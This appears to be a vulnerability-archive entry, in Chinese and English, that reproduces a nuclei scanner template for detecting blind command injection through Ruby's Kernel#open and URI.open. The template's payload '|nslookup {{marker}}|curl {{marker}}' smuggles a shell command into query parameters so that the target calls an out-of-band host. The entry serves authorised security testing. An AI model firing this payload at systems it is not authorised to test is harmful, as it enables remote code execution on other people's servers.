---
title: 'cmdi-ruby-open-rce: Ruby Kernel#open/URI.open RCE'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Ruby Kernel
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/cmdi/ruby-open-rce.yaml
biupoc_url: https://poc.biu.life/ti/ZvTJhwOVASyeIcPK7DweJomAfoe5qtIcTi1_nw5PzdY-5srxfMMhO7pMgRKxmCfDtvRdpd91J6MTM1wIWZY4ECMJBQ
references:
- https://github.com/ARPSyndicate/kenzer-templates/blob/master/nuclei/urlscan/cmdi/ruby-open-rce.yaml
- https://bishopfox.com/blog/ruby-vulnerabilities-exploits
- https://deepsource.com/blog/ruby-security-pitfalls
- https://securitylab.github.com/advisories/GHSL-2024-093_Haven/
- https://paraxial.io/blog/rails-command-injection
- https://github.com/ruby/open-uri/issues/23
- https://www.reddit.com/r/ruby/comments/2xgyse/using_openuri_one_step_away_from_rce/
- https://bugs.ruby-lang.org/issues/19630
---

# cmdi-ruby-open-rce: Ruby Kernel#open/URI.open RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ZvTJhwOVASyeIcPK7DweJomAfoe5qtIcTi1_nw5PzdY-5srxfMMhO7pMgRKxmCfDtvRdpd91J6MTM1wIWZY4ECMJBQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Ruby Kernel
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Ruby's Kernel#open and URI.open enables not only file access but also process invocation by prefixing a pipe symbol (e.g., open(“| ls”)). So, it may lead to Remote Code Execution by using variable input to the argument of Kernel#open and URI.open.

## PoC

```yaml
id: cmdi-ruby-open-rce

info:
  name: Ruby Kernel#open/URI.open RCE
  author: pdteam
  severity: high
  description: |
    Ruby's Kernel#open and URI.open enables not only file access but also process invocation by prefixing a pipe symbol (e.g., open(“| ls”)). So, it may lead to Remote Code Execution by using variable input to the argument of Kernel#open and URI.open.
  reference:
    - https://bishopfox.com/blog/ruby-vulnerabilities-exploits
    - https://codeql.github.com/codeql-query-help/ruby/rb-kernel-open/
  metadata:
    max-request: 1
  tags: cmdi,oast,dast,blind,ruby,rce,vuln

variables:
  marker: "{{interactsh-url}}"

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    stop-at-first-match: true
    payloads:
      interaction:
        - "|nslookup {{marker}}|curl {{marker}}"

    fuzzing:
      - part: query
        fuzz:
          - "{{interaction}}"

    matchers:
      - type: word
        part: interactsh_protocol
        words:
          - "dns"
# digest: 4b0a00483046022100d92df5db8aad5337f3bfd5b6b74ac56650ed4b46a01670f2cc17edfc482eebf70221008653513ecb252e26cbc2c9a2b34a6a150f3017f6eaff6568a00626ac7a8c64f4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cmdi-ruby-open-rce-ruby-kernel-open-uri-open-rce.yaml`](../../pocs/2025/2025_cmdi-ruby-open-rce-ruby-kernel-open-uri-open-rce.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/cmdi/ruby-open-rce.yaml
- https://github.com/ARPSyndicate/kenzer-templates/blob/master/nuclei/urlscan/cmdi/ruby-open-rce.yaml
- https://bishopfox.com/blog/ruby-vulnerabilities-exploits
- https://deepsource.com/blog/ruby-security-pitfalls
- https://securitylab.github.com/advisories/GHSL-2024-093_Haven/
- https://paraxial.io/blog/rails-command-injection
- https://github.com/ruby/open-uri/issues/23
- https://www.reddit.com/r/ruby/comments/2xgyse/using_openuri_one_step_away_from_rce/
- https://bugs.ruby-lang.org/issues/19630
